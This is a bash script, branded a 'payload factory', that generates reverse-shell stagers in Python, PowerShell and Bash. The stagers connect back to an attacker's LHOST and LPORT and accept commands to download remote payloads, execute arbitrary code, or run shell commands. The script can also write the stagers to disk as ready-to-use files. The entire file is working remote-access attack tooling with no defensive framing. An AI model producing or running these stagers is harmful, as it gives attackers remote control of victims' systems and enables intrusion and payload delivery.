#!/bin/bash
# Stager Generator - Creates staged payloads

SCRIPT_DIR="$(dirname "$0")"
BANNER="
\033[1;36m  ╔══════════════════════════════════════╗
\033[1;36m  ║        STAGER GENERATOR             ║
\033[1;36m  ║     BLACKHELIX PAYLOAD FACTORY        ║
\033[1;36m  ╚══════════════════════════════════════╝\033[0m
"

colors() {
    RED='\033[0;31m'
    GREEN='\033[0;32m'
    YELLOW='\033[1;33m'
    BLUE='\033[0;34m'
    NC='\033[0m'
}

generate_python_stager() {
    LHOST=$1
    LPORT=$2
    echo -e "${YELLOW}[*] Python stager:${NC}"
    cat << 'PYEOF'
#!/usr/bin/env python3
import socket, subprocess, os, sys, struct, tempfile, urllib.request, urllib.error

def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect(("PYEOF
    echo -n "$LHOST"
    echo -n ", "
    echo -n "$LPORT"
    cat << 'PYEOF'
))
        while True:
            cmd = s.recv(4096).decode()
            if cmd.startswith("download "):
                url = cmd[9:].strip()
                try:
                    data = urllib.request.urlopen(url, timeout=10).read()
                    fname = "/tmp/stage_" + str(os.getpid())
                    with open(fname, "wb") as f:
                        f.write(data)
                    os.chmod(fname, 0o755)
                    s.send(b"[+] Downloaded to " + fname.encode() + b"\n")
                except Exception as e:
                    s.send(b"[-] " + str(e).encode() + b"\n")
            elif cmd.startswith("exec "):
                code = cmd[5:]
                try:
                    exec(code)
                    s.send(b"[+] Executed\n")
                except Exception as e:
                    s.send(b"[-] " + str(e).encode() + b"\n")
            elif cmd == "exit":
                break
            else:
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                s.send((result.stdout + result.stderr).encode())
    except Exception as e:
        sys.exit(1)
    finally:
        s.close()

if __name__ == "__main__":
    connect()
PYEOF
    echo ""
}

generate_powershell_stager() {
    LHOST=$1
    LPORT=$2
    echo -e "${YELLOW}[*] PowerShell stager:${NC}"
    cat << PSHEOF
\$lhost = "$LHOST"
\$lport = $LPORT
\$client = New-Object System.Net.Sockets.TCPClient(\$lhost, \$lport)
\$stream = \$client.GetStream()
\$bytes = 0..65535 | %{0}
while ((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0) {
    \$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0, \$i)
    if (\$data -match "^download (.+)$") {
        \$url = \$matches[1]
        try {
            \$wc = New-Object System.Net.WebClient
            \$outf = [System.IO.Path]::GetTempFileName() + ".exe"
            \$wc.DownloadFile(\$url, \$outf)
            \$sendback = "[+] Downloaded to \$outf"
        } catch { \$sendback = "[-] " + \$_ }
    } elseif (\$data -eq "exit") { break }
    else {
        \$sendback = (iex \$data 2>&1 | Out-String)
    }
    \$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback + "PS> ")
    \$stream.Write(\$sendbyte,0,\$sendbyte.Length)
    \$stream.Flush()
}
\$client.Close()
PSHEOF
    echo ""
}

generate_bash_stager() {
    LHOST=$1
    LPORT=$2
    echo -e "${YELLOW}[*] Bash stager:${NC}"
    cat << BASHEOF
#!/bin/bash
LHOST=$LHOST
LPORT=$LPORT
exec 3<>/dev/tcp/\$LHOST/\$LPORT
while read -u 3 LINE; do
    case "\$LINE" in
        download*)
            URL=\${LINE#download }
            if command -v wget &>/dev/null; then
                wget -q -O /tmp/stage "\$URL" 2>&3
            elif command -v curl &>/dev/null; then
                curl -s -o /tmp/stage "\$URL" 2>&3
            fi
            chmod +x /tmp/stage
            echo "[+] Downloaded to /tmp/stage" >&3
            ;;
        exec*)
            CODE=\${LINE#exec }
            eval "\$CODE" >&3 2>&3
            echo "[+] Executed" >&3
            ;;
        exit)
            break
            ;;
        *)
            eval "\$LINE" >&3 2>&3
            echo "" >&3
            ;;
    esac
done
exec 3>&-
BASHEOF
    echo ""
}

generate_all() {
    LHOST=$1
    LPORT=$2
    echo -e "\n${GREEN}════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}  STAGER PAYLOADS  |  LHOST: $LHOST  LPORT: $LPORT${NC}"
    echo -e "${GREEN}════════════════════════════════════════════════${NC}\n"
    echo -e "${YELLOW}[*] These stagers connect back and wait for commands.${NC}"
    echo -e "${YELLOW}[*] Supported commands:${NC}"
    echo -e "${YELLOW}    download <url>  - Fetch & save remote payload${NC}"
    echo -e "${YELLOW}    exec <code>     - Execute arbitrary code${NC}"
    echo -e "${YELLOW}    <shell cmd>     - Run any shell command${NC}"
    echo -e "${YELLOW}    exit            - Disconnect${NC}"
    echo ""
    echo "─────────────────────────────────────────────"
    generate_python_stager $LHOST $LPORT
    echo "─────────────────────────────────────────────"
    generate_powershell_stager $LHOST $LPORT
    echo "─────────────────────────────────────────────"
    generate_bash_stager $LHOST $LPORT
}

save_payload() {
    LHOST=$1
    LPORT=$2
    read -p $'\033[1;33m[*] Save stagers to files? (y/n): \033[0m' SAVE
    if [[ "$SAVE" == "y" || "$SAVE" == "Y" ]]; then
        # Python
        cat > "stager.py" << 'PYEOF'
#!/usr/bin/env python3
import socket, subprocess, os, sys, urllib.request

def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect(("PYEOF
        echo -n "$LHOST, $LPORT" >> "stager.py"
        cat >> "stager.py" << 'PYEOF'
))
        while True:
            cmd = s.recv(4096).decode()
            if cmd.startswith("download "):
                url = cmd[9:].strip()
                try:
                    data = urllib.request.urlopen(url, timeout=10).read()
                    fname = "/tmp/stage_" + str(os.getpid())
                    with open(fname, "wb") as f:
                        f.write(data)
                    os.chmod(fname, 0o755)
                    s.send(b"[+] Downloaded\n")
                except Exception as e:
                    s.send(b"[-] " + str(e).encode() + b"\n")
            elif cmd.startswith("exec "):
                try:
                    exec(cmd[5:])
                    s.send(b"[+] Done\n")
                except Exception as e:
                    s.send(b"[-] " + str(e).encode() + b"\n")
            elif cmd == "exit":
                break
            else:
                r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                s.send((r.stdout + r.stderr).encode())
    except:
        sys.exit(1)
    finally:
        s.close()

if __name__ == "__main__":
    connect()
PYEOF
        chmod +x "stager.py" 2>/dev/null
        echo -e "${GREEN}[+] Saved: stager.py${NC}"

        # Bash
        cat > "stager.sh" << BASHEOF
#!/bin/bash
LHOST=$LHOST
LPORT=$LPORT
exec 3<>/dev/tcp/\$LHOST/\$LPORT
while read -u 3 LINE; do
    case "\$LINE" in
        download*)
            URL=\${LINE#download }
            if command -v wget &>/dev/null; then
                wget -q -O /tmp/stage "\$URL"
            elif command -v curl &>/dev/null; then
                curl -s -o /tmp/stage "\$URL"
            fi
            chmod +x /tmp/stage
            echo "[+] Downloaded" >&3
            ;;
        exec*)
            eval "\${LINE#exec }" >&3 2>&3
            echo "[+] Done" >&3
            ;;
        exit) break ;;
        *) eval "\$LINE" >&3 2>&3; echo "" >&3 ;;
    esac
done 2>/dev/null
exec 3>&-
BASHEOF
        chmod +x "stager.sh" 2>/dev/null
        echo -e "${GREEN}[+] Saved: stager.sh${NC}"

        # PowerShell
        cat > "stager.ps1" << PSHEOF
\$lhost = "$LHOST"
\$lport = $LPORT
\$client = New-Object System.Net.Sockets.TCPClient(\$lhost, \$lport)
\$stream = \$client.GetStream()
\$bytes = 0..65535 | %{0}
while ((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0) {
    \$data = ([System.Text.Encoding]::ASCII).GetString(\$bytes,0, \$i)
    if (\$data -match "^download (.+)$") {
        \$url = \$matches[1]
        try {
            \$wc = New-Object System.Net.WebClient
            \$outf = [System.IO.Path]::GetTempFileName() + ".exe"
            \$wc.DownloadFile(\$url, \$outf)
            \$sendback = "[+] Downloaded"
        } catch { \$sendback = "[-] Error" }
    } elseif (\$data -eq "exit") { break }
    else { \$sendback = (iex \$data 2>&1 | Out-String) }
    \$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback + "PS> ")
    \$stream.Write(\$sendbyte,0,\$sendbyte.Length)
    \$stream.Flush()
}
\$client.Close()
PSHEOF
        echo -e "${GREEN}[+] Saved: stager.ps1${NC}"
    fi
}

main() {
    echo -e "$BANNER"
    read -p $'\033[1;36m[*] LHOST (your IP): \033[0m' LHOST
    read -p $'\033[1;36m[*] LPORT (your port): \033[0m' LPORT
    if [[ -z "$LHOST" || -z "$LPORT" ]]; then
        echo -e "${RED}[-] LHOST and LPORT required${NC}"
        exit 1
    fi
    generate_all $LHOST $LPORT
    save_payload $LHOST $LPORT
}

main
